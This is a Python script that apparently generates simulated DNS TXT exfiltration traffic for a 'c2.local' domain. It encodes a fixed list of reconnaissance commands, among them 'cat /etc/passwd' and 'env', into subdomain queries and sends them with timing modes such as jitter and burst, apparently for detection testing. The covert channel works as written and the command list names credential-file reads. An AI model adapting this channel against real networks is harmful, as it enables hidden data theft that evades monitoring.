"""
DNS TXT record exfiltration channel.

Encodes commands as hex/b64 subdomains and queries the victim's DNS server
for TXT records. The victim DNS server on port 5353 logs the queries.

Distinct from DoH: uses raw UDP DNS (port 53/5353), not HTTPS.
Traffic pattern: short UDP bursts, very low payload entropy.
"""
import argparse
import os
import random
import time
from random import gauss

import dns.message
import dns.query
import dns.rdatatype


FAKE_COMMANDS = [
    "whoami", "ls /tmp", "id", "hostname", "ifconfig",
    "cat /etc/passwd", "ps aux", "netstat -an", "uname -a", "env",
]

ENCODERS = {
    "hex":  lambda s: s.encode().hex(),
    "b64":  lambda s: __import__("base64").b64encode(s.encode()).decode().rstrip("=").replace("+", "x").replace("/", "y"),
    "b32":  lambda s: __import__("base64").b32encode(s.encode()).decode().rstrip("=").lower(),
}


def build_query_domain(cmd: str, encoding: str, seq: int) -> str:
    encoded = ENCODERS[encoding](cmd)
    chunk = encoded[:30]
    return f"{seq:04x}.{chunk}.data.c2.local"


def send_dns_txt_query(server: str, port: int, domain: str) -> None:
    try:
        q = dns.message.make_query(domain, dns.rdatatype.TXT)
        dns.query.udp(q, server, port=port, timeout=3)
        print(f"[DNS-TXT] queried {domain[:50]}")
    except Exception as exc:
        print(f"[DNS-TXT] query failed: {exc}")


def sleep_normal(interval):  time.sleep(interval)
def sleep_jitter(interval):  time.sleep(max(0.1, interval + gauss(0, interval * 0.3)))
def sleep_random(interval):
    delay = random.choice([
        random.uniform(0.1, interval * 0.8),
        random.uniform(interval * 0.8, interval * 2.5),
        random.uniform(interval * 2.5, interval * 6.0),
    ])
    time.sleep(max(0.1, delay))


def run_burst(server, port, commands, cmd_index, interval, encoding):
    count = random.randint(3, 8)
    for _ in range(count):
        cmd = commands[cmd_index % len(commands)]
        domain = build_query_domain(cmd, encoding, cmd_index)
        send_dns_txt_query(server, port, domain)
        cmd_index += 1
        time.sleep(random.uniform(0.05, 0.2))
    time.sleep(interval * random.uniform(3, 7))
    return cmd_index


def run_random(server, port, commands, cmd_index, interval, encoding):
    if random.random() < 0.35:
        return run_burst(server, port, commands, cmd_index,
                         max(0.5, interval * random.uniform(0.5, 1.5)), encoding)
    cmd = commands[cmd_index % len(commands)]
    domain = build_query_domain(cmd, encoding, cmd_index)
    send_dns_txt_query(server, port, domain)
    cmd_index += 1
    sleep_random(interval)
    return cmd_index


def main():
    parser = argparse.ArgumentParser(description="DNS TXT record exfiltration channel")
    parser.add_argument("--server", required=True, help="Victim DNS server IP")
    parser.add_argument("--port", type=int, default=5353, help="DNS port (default: 5353)")
    parser.add_argument("--interval", type=float, default=3.0)
    parser.add_argument("--mode", choices=["normal", "jitter", "burst", "random"], default="normal")
    parser.add_argument("--encoding", choices=["hex", "b64", "b32"], default="hex")
    args = parser.parse_args()

    print(f"[DNS-TXT] server={args.server}:{args.port} mode={args.mode} encoding={args.encoding}")

    cmd_index = 0
    while True:
        if args.mode == "burst":
            cmd_index = run_burst(args.server, args.port, FAKE_COMMANDS,
                                  cmd_index, args.interval, args.encoding)
        elif args.mode == "random":
            cmd_index = run_random(args.server, args.port, FAKE_COMMANDS,
                                   cmd_index, args.interval, args.encoding)
        else:
            cmd = FAKE_COMMANDS[cmd_index % len(FAKE_COMMANDS)]
            domain = build_query_domain(cmd, args.encoding, cmd_index)
            send_dns_txt_query(args.server, args.port, domain)
            cmd_index += 1
            if args.mode == "normal":
                sleep_normal(args.interval)
            else:
                sleep_jitter(args.interval)


if __name__ == "__main__":
    main()
